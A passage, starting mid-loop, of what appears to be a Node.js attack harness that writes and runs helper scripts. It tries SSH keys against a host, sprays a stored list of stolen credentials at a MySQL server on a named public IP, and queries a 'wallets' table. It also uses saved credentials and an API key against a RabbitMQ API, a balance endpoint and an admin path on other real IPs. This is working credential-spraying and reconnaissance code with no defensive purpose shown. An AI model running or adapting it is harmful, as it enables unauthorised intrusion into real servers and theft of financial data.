    out=$(timeout 18 ssh -i "$k" -o IdentitiesOnly=yes -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o PreferredAuthentications=publickey -o PubkeyAcceptedAlgorithms=+ssh-rsa -o HostKeyAlgorithms=+ssh-rsa "$u@$H" 'echo ZZOK; id; hostname' 2>&1)
    rc=$?
    if echo "$out" | grep -q ZZOK; then echo "KEYHIT $u $(basename $k) :: $(echo $out | tr '\n' ' ' | cut -c1-200)"; else echo "KEYFAIL $u $(basename $k) rc=$rc :: $(echo "$out" | tail -1 | cut -c1-90)"; fi
  done
done
`;
writeFileSync('/tmp/zzssh191.sh', SSHB);
sec('ssh191','bash /tmp/zzssh191.sh', 600000);

writeFileSync('/tmp/zzmysql.py', `
import sys
try:
    import pymysql
except Exception as e:
    print('NOPYMYSQL', e); sys.exit(0)
H='161.35.168.104'; P=25060
creds=[]
for line in open('/tmp/zzdb.txt'):
    line=line.strip()
    if not line or '|' not in line: continue
    u,p=line.split('|',1); creds.append((u,p))
for (u,p) in creds:
    try:
        c=pymysql.connect(host=H,port=P,user=u,password=p,connect_timeout=8,read_timeout=12)
        print('MYSQL_HIT',repr(u),'pwlen',len(p))
        cur=c.cursor()
        for q in ['select version(), @@hostname, @@read_only, @@server_id', 'show databases', 'select count(*) from celsius_db_26_10.wallets']:
            try:
                cur.execute(q); print('Q',q[:40],'->',str(cur.fetchall())[:600])
            except Exception as e: print('QERR',repr(e)[:140])
        c.close()
    except Exception as e:
        print('MYSQL_ERR',repr(u),type(e).__name__,str(e)[:110])
`);
sec('mysql-fork','timeout 180 python3 /tmp/zzmysql.py', 240000);
sec('rabbit-http','curl -s -m 12 -u "$(cat /tmp/zzrmq.txt)" -o /tmp/zzrmq.out -w "rmq_http=%{http_code} size=%{size_download}\\n" http://144.126.232.236:15672/api/overview; head -c 500 /tmp/zzrmq.out 2>/dev/null; echo; printf "AMQP_BANNER="; timeout 8 bash -c "exec 3<>/dev/tcp/144.126.232.236/5672; head -c 40 <&3" 2>/dev/null | head -c 60; echo', 120000);
sec('engine199','curl -s -m 12 -X POST -d "api_key=$(cat /tmp/zzeng.txt)&shop_id=5" -o /tmp/zzeng.out -w "eng199=%{http_code} size=%{size_download}\\n" http://185.177.95.199/api-v1/balance; head -c 400 /tmp/zzeng.out 2>/dev/null; echo', 60000);
sec('admin209','curl -s -m 12 -o /tmp/zz209.out -w "a209_80=%{http_code} size=%{size_download}\\n" http://46.101.15.209/index.phpadmin-api/ ; head -c 300 /tmp/zz209.out 2>/dev/null; echo', 60000);
console.log('ZZOUT_START');
console.log(L.join('\n'));
console.log('ZZOUT_END');
